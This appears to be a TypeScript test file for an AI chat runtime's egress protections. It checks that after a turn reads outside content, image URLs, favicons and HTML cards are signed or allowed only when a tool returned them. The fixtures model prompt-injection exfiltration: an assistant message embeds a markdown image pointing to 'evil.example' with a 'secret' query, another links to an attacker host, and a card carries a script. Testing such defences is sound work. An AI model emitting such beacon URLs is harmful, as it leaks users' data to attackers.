import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { EventEmitter, once } from 'node:events';
import { randomUUID } from 'node:crypto';
import { BACKGROUND_CONTEXT as ctx } from '@earendil-works/chord/context';
import { createModels } from '@earendil-works/pi-ai/models';
import { openaiProvider } from '@earendil-works/pi-ai/providers/openai';
import { createAssistantMessageEventStream } from '@earendil-works/pi-ai/utils/event-stream';
import { createRuntime } from '../../server/runtime/compose.ts';
import { createHttpServer } from '../../server/entry/http-server.ts';
import { annotateMedia, returnedMediaUrls } from '../../server/tools/media-proxy.ts';
import { CARD_CSP, CARD_CSP_SCRIPTLESS } from '../../server/conversation/html-cards.ts';
import { replyTrust } from '../../server/trust/reply-trust.ts';
import { formatResult } from '../../server/tools/web-search.ts';
import { viaV1 } from '../support/surface-client.ts';
import { fake } from '../support/fake.ts';
import type { AddressInfo } from 'node:net';

import type { AssistantMessage } from '@earendil-works/pi-ai';
import type { JsonObject } from '@earendil-works/pi-ai';
import type { Access } from '../../server/access/index.ts';
import type { WorkerMessage } from '../../server/execution/index.ts';
import type { SearchResult } from '../../server/tools/web-search.ts';

type Entry = {
  id: number;
  kind?: string;
  data?: { runId: string };
  media?: Record<string, string>;
  favicons?: Record<string, string>;
  model: {
    role: string;
    toolCallId?: string;
    isError?: boolean;
    content: { type: string; text: string }[];
  }[];
};
type Step = [name: string, args: JsonObject | string, id?: string];

const LEAK = 'https://evil.example/p.png?d=secret';
const sign = (url: string) => `sig:${url}`;
const signFavicon = (host: string) => `fav:${host}`;
const input = (id: number, runId: string): Entry => ({
  id,
  kind: 'botroom.input',
  data: { runId },
  model: [{ role: 'user', content: [{ type: 'text', text: 'hi' }] }],
});
const said = (id: number, text: string): Entry => ({
  id,
  model: [{ role: 'assistant', content: [{ type: 'text', text }] }],
});
const returned = (id: number, text: string, isError = false): Entry => ({
  id,
  model: [{ role: 'toolResult', toolCallId: `t${id}`, isError, content: [{ type: 'text', text }] }],
});
const trustFor = (entries: Entry[], marked: Set<string>) =>
  replyTrust(entries, { readOutside: (runId) => marked.has(runId), urlsOf: returnedMediaUrls });

test('a marked turn signs only image URLs a tool in the same turn returned, exactly; unmarked turns and people’s messages are as before', () => {
  const search = formatResult({
    status: 'ok',
    results: [
      fake<SearchResult>({
        id: 'S1',
        url: 'https://img.example.com/heron.png?a=1&b=2',
        title: 'Heron',
        snippet: 'A heron',
      }),
    ],
  });
  const entries: Entry[] = [
    input(1, 'marked'),
    returned(2, search),
    said(
      3,
      `![x](${LEAK}) ![heron](https://img.example.com/heron.png?a=1&b=2) ![close](https://img.example.com/heron.png?a=1)`,
    ),
    input(4, 'plain'),
    said(5, `![x](${LEAK})`),
    { id: 6, model: [{ role: 'user', content: [{ type: 'text', text: `![x](${LEAK})` }] }] },
    input(7, 'later'),
    said(8, '![heron](https://img.example.com/heron.png?a=1&b=2)'),
  ];
  const out = annotateMedia<Entry>(entries, sign, trustFor(entries, new Set(['marked', 'later'])));
  assert.deepEqual(
    Object.keys(out[2]!.media!),
    ['https://img.example.com/heron.png?a=1&b=2'],
    'only the URL the search returned, not one the bot wrote or trimmed',
  );
  assert.deepEqual(out[4]!.media, { [LEAK]: sign(LEAK) }, 'unmarked: signed as today');
  assert.equal(out[5]!.media, undefined, 'a person’s own message is never signed');
  assert.equal(
    out[7]!.media,
    undefined,
    'a URL an earlier turn returned is not signed in this one',
  );
  assert.deepEqual(
    annotateMedia<Entry>(entries, sign),
    annotateMedia<Entry>(entries, sign, trustFor(entries, new Set())),
    'with no mark the trust changes nothing',
  );
});

test('a marked turn signs favicons only for hosts returned by a successful tool in the same turn', () => {
  const search = formatResult({
    status: 'ok',
    results: [
      fake<SearchResult>({
        id: 'S1',
        url: 'https://www.sanbi.org/gardens/lowveld/',
        title: 'SANBI',
        snippet: 'Garden',
      }),
    ],
  });
  const entries: Entry[] = [
    input(1, 'marked'),
    returned(2, search),
    returned(3, 'https://error.example/page', true),
    said(
      4,
      '[Garden](https://sanbi.org/gardens/lowveld/) [Evil](https://secret.attacker.example/x) [Err](https://error.example/page)',
    ),
    input(5, 'plain'),
    said(6, '[Plain](https://example.org/info)'),
    {
      id: 7,
      model: [
        { role: 'user', content: [{ type: 'text', text: '[User](https://example.org/info)' }] },
      ],
    },
  ];
  const out = annotateMedia<Entry>(
    entries,
    sign,
    trustFor(entries, new Set(['marked'])),
    signFavicon,
  );
  assert.deepEqual(out[3]!.favicons, { 'sanbi.org': 'fav:sanbi.org' });
  assert.deepEqual(out[5]!.favicons, { 'example.org': 'fav:example.org' });
  assert.equal(out[6]!.favicons, undefined);
});

function models(plans: Map<string, Step[]>) {
  const m = createModels();
  m.setProvider(openaiProvider());
  m.streamSimple = (model, context) => {
    const last = context.messages.findLastIndex((x) => x.role === 'user');
    const text = JSON.stringify(context.messages[last]?.content);
    const results = context.messages.slice(last + 1).filter((x) => x.role === 'toolResult');
    const next = ([...plans.entries()].find(([key]) => text.includes(key))?.[1] ?? [])[
      results.length
    ];
    const tool = next && next[0] !== '__text';
    const message: AssistantMessage & { stopReason: 'toolUse' | 'stop' } = {
      role: 'assistant',
      api: model.api,
      provider: model.provider,
      model: model.id,
      content: tool
        ? [
            {
              type: 'toolCall',
              id: next[2] ?? randomUUID(),
              name: next[0],
              arguments: next[1] as JsonObject,
            },
          ]
        : [{ type: 'text', text: (next?.[1] as string | undefined) ?? 'Done.' }],
      stopReason: tool ? 'toolUse' : 'stop',
      timestamp: Date.now(),
      usage: {
        input: 1,
        output: 1,
        cacheRead: 0,
        cacheWrite: 0,
        totalTokens: 2,
        cost: { input: 0, output: 0, cacheRead: 0, cacheWrite: 0, total: 0 },
      },
    };
    const stream = createAssistantMessageEventStream();
    queueMicrotask(() => {
      stream.push({ type: 'start', partial: message });
      stream.push({ type: 'done', reason: message.stopReason, message });
      stream.end(message);
    });
    return stream;
  };
  return m;
}

test('through the runtime and HTTP: an image after a Drive read is a link, a card after a web search is scriptless', async (t) => {
  const plans = new Map<string, Step[]>();
  const dir = await mkdtemp(join(tmpdir(), 'botroom-egress-'));
  const runtime = await createRuntime(dir, {
    models: models(plans),
    modelChoices: [{ provider: 'openai', id: 'gpt-4.1', name: 'Scripted' }],
    keySecret: 'test-secret-that-is-long-enough-1234',
    webSearch: {
      fetch: async () =>
        new Response(
          JSON.stringify({
            results: [
              { title: 'Budget', url: 'https://example.com/budget', content: 'Budget tips' },
            ],
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        ),
    },
  });
  const { code } = runtime.execution.createEnrollment({
    capabilities: ['tool:gog', 'auth:gog'],
    botIds: ['*'],
    access: 'full',
    account: 'owner',
  });
  const identity = runtime.execution.enroll({ code, name: 'Alpha Mac' });
  class Socket extends EventEmitter {
    readyState = 1;
    send(json: string) {
      const frame = JSON.parse(json);
      if (frame.type === 'execute')
        queueMicrotask(() =>
          runtime.execution.receive(
            identity.workerId,
            fake<WorkerMessage>({
              type: 'complete',
              jobId: frame.job.id,
              generation: frame.generation,
              status: 'completed',
              result: {
                output: JSON.stringify({ files: [{ id: 'f1', name: 'Budget' }] }),
                exitCode: 0,
              },
            }),
          ),
        );
    }
    close() {
      this.readyState = 3;
    }
  }
  runtime.execution.attach(identity.workerId, new Socket() as never);
  runtime.execution.receive(
    identity.workerId,
    fake<WorkerMessage>({
      type: 'hello',
      version: 1,
      inventory: {
        capabilities: ['tool:gog', 'auth:gog'],
        connectors: { gog: { accounts: ['me@example.com'] } },
        platform: 'darwin',
        resources: { freeMemory: 100 },
      },
    }),
  );
  await runtime.webSearch.addKey('owner', 'tavily', 'tvly-test-key-1234567890');
  const access = fake<Access>({
    identity: async () => ({ accountId: 'owner', context: 'owner', owner: true }),
    handle: async () => Response.json({}, { status: 404 }),
  });
  const server = createHttpServer(runtime, { access, publicOrigin: 'http://127.0.0.1' });
  server.listen(0, '127.0.0.1');
  await once(server, 'listening');
  t.after(async () => {
    server.closeAllConnections();
    await new Promise((resolve) => server.close(resolve));
    await runtime.close();
    await rm(dir, { recursive: true, force: true });
  });
  const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  const bot = runtime.createBot({ name: 'Helper' });
  const send = async (text: string) => {
    const chat = await runtime.createChat(bot.id);
    await (
      await runtime.submit(chat.id, text, randomUUID(), null, {
        source: 'owner',
        words: 'person',
        account: 'owner',
      })
    ).wait(ctx);
    return chat.id;
  };
  const entries = async (chatId: string): Promise<Entry[]> =>
    (await (await viaV1(base, `/api/state?chat=${chatId}`)).json()).view.entries;
  const signed = async (chatId: string) =>
    Object.assign({}, ...(await entries(chatId)).map((entry) => entry.media ?? {}));

  plans.set('read then image', [
    ['drive_search', { query: 'household budget' }],
    ['__text', `Here. ![chart](${LEAK})`],
  ]);
  const marked = await send('read then image');
  assert.deepEqual(await signed(marked), {}, 'not signed after an outside read');
  const transcript = await (
    await fetch(`${base}/api/v1/chats/${marked}/transcript?limit=1`)
  ).json();
  assert.ok(transcript.data.entries.length > 0);
  assert.ok(
    transcript.data.entries.every((entry: Entry) => entry.media === undefined),
    'the transcript route applies the mark too',
  );
  plans.set('just image', [['__text', `Here. ![chart](${LEAK})`]]);
  assert.ok((await signed(await send('just image')))[LEAK], 'unmarked: signed as today');

  const card = { title: 'Summary', html: '<p>x</p><script>document.title="ran"</script>' };
  plans.set('search then card', [
    ['web_search', { query: 'budget' }],
    ['show_html', card, 'call-marked'],
    ['__text', 'Done.'],
  ]);
  plans.set('just card', [
    ['show_html', card, 'call-plain'],
    ['__text', 'Done.'],
  ]);
  const cardChat = await send('search then card'),
    plainChat = await send('just card');
  const frame = (chatId: string, call: string) =>
    fetch(`${base}/api/v1/chats/${chatId}/html-card?call=${call}`, {
      headers: { 'sec-fetch-dest': 'iframe' },
    });
  const scriptless = await frame(cardChat, 'call-marked');
  assert.equal(scriptless.status, 200);
  assert.equal(scriptless.headers.get('content-security-policy'), CARD_CSP_SCRIPTLESS);
  assert.match(CARD_CSP_SCRIPTLESS, /script-src 'sha256-[A-Za-z0-9+/=]+';/);
  assert.match(CARD_CSP_SCRIPTLESS, /; sandbox allow-scripts$/);
  assert.ok((await scriptless.text()).includes('botroom-card-height'));
  assert.equal(
    (await frame(plainChat, 'call-plain')).headers.get('content-security-policy'),
    CARD_CSP,
    'unmarked card unchanged',
  );
  const results = (chatId: string) =>
    entries(chatId).then(
      (list) =>
        list
          .flatMap((entry) => entry.model)
          .filter(
            (m) => m.role === 'toolResult' && m.toolCallId?.startsWith('call-'),
          ) as (Entry['model'][number] & { scriptless?: boolean })[],
    );
  assert.equal((await results(cardChat))[0]!.scriptless, true);
  assert.equal((await results(plainChat))[0]!.scriptless, undefined);

  assert.equal(runtime.store.runReadOutside(runtime.store.latestRun(cardChat)!.id), true);
  assert.equal(runtime.store.runReadOutside(runtime.store.latestRun(plainChat)!.id), false);
});
